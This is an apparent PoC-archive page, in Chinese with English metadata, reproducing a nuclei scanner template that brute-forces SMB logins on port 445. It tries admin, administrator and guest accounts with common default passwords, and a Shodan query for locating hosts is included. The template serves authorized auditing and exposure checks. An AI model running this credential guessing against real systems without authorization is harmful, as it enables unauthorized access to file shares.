---
title: 'smb-default-creds: SMB Default Credential - Bruteforce'
cve: ''
severity: 高危
type: ''
vendor: dionaea
product: SMB Default Creds
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/smb/smb-default-creds.yaml
biupoc_url: https://poc.biu.life/ti/xglyTDbuiActlHzO6Frb931dfa0lGDzNxbN3RPvYv4ym1JDM38BiVpa5EpMPk29nktPl9GfMluFI_U7Nl-qJ2tfNYfaAsEO_
references:
- https://forum.greenbone.net/t/smb-brute-force-logins-with-default-credentials-case-sensitive/11303
- https://vulners.com/openvas/OPENVAS:1361412562310804449
- https://blog.systemsengineering.com/blog/defend-your-smb-against-brute-force-attacks-8-essential-strategies
- https://www.vectra.ai/detections/smb-brute-force
- https://github.com/aw-junaid/Black-Hat-Python/blob/main/Python%20Tools/Password%20Attacks/SMB%20Brute%20Force%20Tool.md
- https://live.paloaltonetworks.com/t5/general-topics/smb-smb-user-password-brute-force-attempt/td-p/96731
- https://learn.microsoft.com/en-us/windows-server/storage/file-server/configure-smb-authentication-rate-limiter
- https://s4e.io/tools/smb-default-credential-detection-scanner
- https://pentest-tools.com/vulnerabilities-exploits/smb-brute-force-logins-with-default-credentials_9859
- https://nmap.org/nsedoc/scripts/smb-brute.html
- https://openvas-discuss.wald.intevation.narkive.com/pbOEh4V6/smb-brute-force-logins-with-default-credentials
---

# smb-default-creds: SMB Default Credential - Bruteforce

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xglyTDbuiActlHzO6Frb931dfa0lGDzNxbN3RPvYv4ym1JDM38BiVpa5EpMPk29nktPl9GfMluFI_U7Nl-qJ2tfNYfaAsEO_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SMB Default Creds
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Attempts to guess username/password combinations over SMB.

## PoC

```yaml
id: smb-default-creds

info:
  name: SMB Default Credential - Bruteforce
  author: pussycat0x
  severity: high
  description: |
    Attempts to guess username/password combinations over SMB.
  reference:
    - https://nmap.org/nsedoc/scripts/smb-brute.html
  metadata:
    verified: true
    max-request: 9
    shodan-query: "port:445"
    product: dionaea
    vendor: dionaea
  tags: js,network,smb,enum,default,bruteforce,discovery

javascript:
  - pre-condition: |
      isPortOpen(Host,Port);
    code: |
      var m = require("nuclei/smb");
      var c = new m.SMBClient();
      var response = c.ListShares(Host, Port, User, Pass);
      response;

    args:
      Host: "{{Host}}"
      Port: "445"
      User: "{{usernames}}"
      Pass: "{{passwords}}"

    attack: clusterbomb
    payloads:
      usernames:
        - 'admin'
        - 'administrator'
        - 'guest'
      passwords:
        - 'admin'
        - 'password'
        - 'guest'

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - 'response != "[]"'
          - 'success == true'
        condition: and
# digest: 4a0a004730450220423768d61d69acfdd8e9d931afa253611b039ea8b515a2a9acc62a40ff768ccc022100e6a9d9a03da49e2e173ea503935fc34bed9a88d109334ebdc988d6931fe629b3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_smb-default-creds-smb-default-credential-bruteforce.yaml`](../../pocs/2025/2025_smb-default-creds-smb-default-credential-bruteforce.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/javascript/enumeration/smb/smb-default-creds.yaml
- https://forum.greenbone.net/t/smb-brute-force-logins-with-default-credentials-case-sensitive/11303
- https://vulners.com/openvas/OPENVAS:1361412562310804449
- https://blog.systemsengineering.com/blog/defend-your-smb-against-brute-force-attacks-8-essential-strategies
- https://www.vectra.ai/detections/smb-brute-force
- https://github.com/aw-junaid/Black-Hat-Python/blob/main/Python%20Tools/Password%20Attacks/SMB%20Brute%20Force%20Tool.md
- https://live.paloaltonetworks.com/t5/general-topics/smb-smb-user-password-brute-force-attempt/td-p/96731
- https://learn.microsoft.com/en-us/windows-server/storage/file-server/configure-smb-authentication-rate-limiter
- https://s4e.io/tools/smb-default-credential-detection-scanner
- https://pentest-tools.com/vulnerabilities-exploits/smb-brute-force-logins-with-default-credentials_9859
- https://nmap.org/nsedoc/scripts/smb-brute.html
- https://openvas-discuss.wald.intevation.narkive.com/pbOEh4V6/smb-brute-force-logins-with-default-credentials
